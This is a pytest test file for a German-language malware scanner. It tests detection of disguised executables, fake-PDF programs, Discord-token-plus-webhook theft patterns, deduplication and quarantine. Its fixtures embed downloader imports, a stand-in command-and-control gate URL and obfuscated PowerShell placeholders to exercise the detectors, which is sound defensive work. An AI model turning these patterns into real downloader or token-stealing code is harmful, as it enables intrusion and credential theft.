    assert S.tarn_wort("FreeRobux-Generator.exe") == "Robux"
    assert S.tarn_wort("KMSpico.exe") == "KMSpico"
    assert S.tarn_wort("Key-Gen.exe") == "Keygen"
    assert S.tarn_wort("Free-Nitro-Gen.exe") == "Nitro-Generator"
    assert S.tarn_wort("Cheat-Loader.exe") == "Cheat"
    for harmlos in ("Nova-Codegenerator.exe", "api-ms-win-core-libraryloader-l1-1-0.dll", "BLSE.Loader.exe",
                    "Community.PowerToys.Run.Plugin.ValueGenerator.resources.dll", "PasswordGenerator.exe",
                    "IObitUnlocker.exe", "anticheat-smp.jar", "javax.inject-1.jar"):
        assert S.tarn_wort(harmlos) is None, harmlos


def test_tarnname_nur_fuer_programme_und_wo_downloads_ankommen():
    dl = "c:\\users\\u\\downloads\\"
    assert V.datei_bewerten(dl + "Crack.exe", ORTE).regeln == ["tarnname"]
    assert V.datei_bewerten(dl + "cheats.js", ORTE) is None                       # Quelltext eines Spiels
    assert V.datei_bewerten("c:\\users\\u\\appdata\\roaming\\wemod\\Cheat.exe", ORTE, web=False) is None


def test_echter_defender_ist_kein_getarnter_windows_name():
    echt = "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.26100.4-0\\MsMpEng.exe"
    assert S.datei_regeln_mit_ids(echt, ORTE, None)[0] is None
    stufe, gruende, ids = S.datei_regeln_mit_ids("c:\\users\\u\\downloads\\svchost.exe", ORTE, None)
    assert stufe == "hoch" and ids == ["systemname"] and "startet Windows-Dienste" in gruende[0]
    assert "\u201ec:\\users\\u\\downloads\u201c" in gruende[0]


def test_einzelner_schwacher_befehl_ist_kein_fund_und_belege_nennen_die_zeile():
    assert V.inhalt_pruefen("build.ps1", f"echo los\n{LADEN}") == (None, [])        # nur Nachladen
    assert V.inhalt_pruefen("x.py", f"requests.post('{WEBHOOK}', json=n)") == (None, [])  # Webhook ohne Diebstahl
    assert V.inhalt_pruefen("x.py", f"open(r'{DISCORD}')", web=False) == (None, [])
    stufe, gruende = V.inhalt_pruefen("x.py", f"a = 1\np = r'{DISCORD}'\nrequests.post('{WEBHOOK}', data=tok)")
    assert stufe == "hoch" and "Zeile 2:" in gruende[0] and "Zeile 3:" in gruende[0]


def test_mz_ohne_programmkopf_ist_keine_echte_tarnung(tmp_path):
    ordner = tmp_path / "scan"
    ordner.mkdir()
    (ordner / "rechnung.pdf").write_bytes(b"MZ\x90\x00" + b"\x00" * 100)
    job = V.ScanJob("ordner", str(ordner), orte=ORTE, defender=None, system=None)
    job.lauf()
    (b,) = job.befunde
    assert b.stufe == "niedrig" and "keinen g\u00fcltigen Programm-Kopf" in b.gruende[0]


def test_programm_mit_falscher_endung_bekommt_belege_aus_der_datei(tmp_path):
    ordner = tmp_path / "scan"
    ordner.mkdir()
    pe = mini_pe({"urlmon.dll": ["URLDownloadToFileW"], "kernel32.dll": ["CreateProcessW"]},
                 texte=[_s("http://45.13.", "12.7/gate.php").encode()], angaben={"OriginalFilename": "stub.exe"})
    (ordner / "Rechnung.pdf").write_bytes(pe)
    job = V.ScanJob("ordner", str(ordner), orte=ORTE, defender=None, system=None)
    job.lauf()
    (b,) = job.befunde
    text = " ".join(b.gruende)
    assert b.stufe == "hoch" and "64-Bit" in text and "\u201estub.exe\u201c" in text
    assert "URLDownloadToFileW" in text and "45.13.12.7" in text and "Downloader" in text
    assert b.zerlegt and any(t["titel"] == "Was es kann" for t in b.zerlegt["teile"])


def test_gleiche_funde_werden_zusammengefasst(tmp_path):
    ordner = tmp_path / "scan"
    for i in range(10):                                   # 10x dieselbe Datei (wie liegen gebliebene Testordner)
        d = ordner / f"lauf{i}"
        d.mkdir(parents=True)
        (d / "rechnung.pdf").write_bytes(mini_pe())
    for v in ("1.0", "2.0"):                              # dasselbe Programm in zwei Versionen
        d = ordner / f"version{v}"
        d.mkdir()
        (d / "Crack.exe").write_bytes(mini_pe(zeit=1_700_000_000 + int(float(v))))
    karten = []
    job = V.ScanJob("ordner", str(ordner), orte=ORTE, defender=None, system=None, fund_melden=karten.append)
    job.lauf()
    namen = {b.titel: b for b in job.befunde}
    assert sorted(namen) == ["Crack.exe", "rechnung.pdf"]
    assert len(namen["rechnung.pdf"].weitere) == 9 and namen["rechnung.pdf"].gleich == "datei"
    assert len(namen["Crack.exe"].weitere) == 1 and namen["Crack.exe"].gleich == "programm"
    assert job.zustand()["funde"]["hoch"] + job.zustand()["funde"]["mittel"] == 2


def test_gueltig_signierte_namensfunde_werden_entlastet(tmp_path):
    ordner = tmp_path / "scan"
    ordner.mkdir()
    (ordner / "Cheat.exe").write_bytes(mini_pe())
    (ordner / "Hack.exe").write_bytes(mini_pe(zeit=5))
    (ordner / "svchost.exe").write_bytes(mini_pe(zeit=7))
    sigs = {str(ordner / "Cheat.exe").lower(): {"status": "Valid", "signer": "WeMod Inc."},
            str(ordner / "svchost.exe").lower(): {"status": "Valid", "signer": "Fremde GmbH"}}
    weg = []
    job = V.ScanJob("ordner", str(ordner), orte=ORTE, defender=None, system=None, signaturen=lambda p: sigs,
                    fund_entfernen=weg.append)
    job.lauf()
    assert sorted(b.titel for b in job.befunde) == ["Hack.exe", "svchost.exe"]   # Windows-Name braucht Microsoft
    assert [b.titel for b in weg] == ["Cheat.exe"]


def test_nova_eigene_laesst_den_desktop_nicht_aus(tmp_path):
    eigene = V.nova_eigene(tmp_path)
    assert str(tmp_path) not in eigene
    assert str(tmp_path / "data") in eigene and str(tmp_path / "workspace\\.journal") in eigene
    assert str(tmp_path / "KI-App.exe") in eigene


def test_zerlegen_und_quarantaene_fuer_alle_kopien(tmp_path):
    behandelt = []

    def behandeln_fake(root, b, *, endgueltig, eigene):
        behandelt.append(Path(b.pfad).parent.name)
        return {"ok": True, "text": f"{b.titel} weg"}

    ordner = tmp_path / "proben"
    for i in range(3):
        d = ordner / f"k{i}"
        d.mkdir(parents=True)
        (d / "rechnung.pdf").write_bytes(mini_pe({"kernel32.dll": ["CreateProcessW"]}))
    fabrik = lambda umfang, o, **k: V.ScanJob(umfang, o, orte=ORTE, defender=None, system=None, **k)  # noqa: E731
    vs = V.Virenscanner(tmp_path / "nova", lambda e: None, job_fabrik=fabrik, behandeln_fn=behandeln_fake,
                        defender_update=lambda: "")
    vs.starten("ordner", str(ordner))
    _warten(vs)
    (karte,) = vs.zustand()["befunde"]
    assert len(karte["weitere"]) == 2 and "regeln" not in karte
    b = vs.befunde[karte["id"]]
    b.zerlegt = None
    assert vs.aktion("zerlegen", karte["id"])["ok"]
    ende = time.monotonic() + 10
    while b.zerlegt is None and time.monotonic() < ende:
        time.sleep(0.02)
    assert b.zerlegt["titel"] == "rechnung.pdf" and not b.zerlegt_laeuft
    r = vs.aktion("quarantaene", karte["id"])
    assert r["ok"] and sorted(behandelt) == ["k0", "k1", "k2"]
    vs.aktion("ignorieren", karte["id"])
    assert len(vs.ignoriert) == 3                          # alle Orte bleiben still


def test_zerlegen_bericht_fuer_skripte_zeigt_die_stellen(tmp_path):
    p = tmp_path / "start.ps1"
    p.write_text(f"Write-Host hallo\npowershell {VERSTECKT} {VERSCHL}\n", encoding="utf-8")
    r = V.zerlegen_bericht(str(p))
    titel = [t["titel"] for t in r["teile"]]
    assert titel[0] == "\u00dcberblick" and "lesbarer Text" in r["teile"][0]["zeilen"][0]
    stellen = next(t for t in r["teile"] if t["titel"].startswith("Auff"))
    assert "Zeile 2:" in stellen["zeilen"][0]
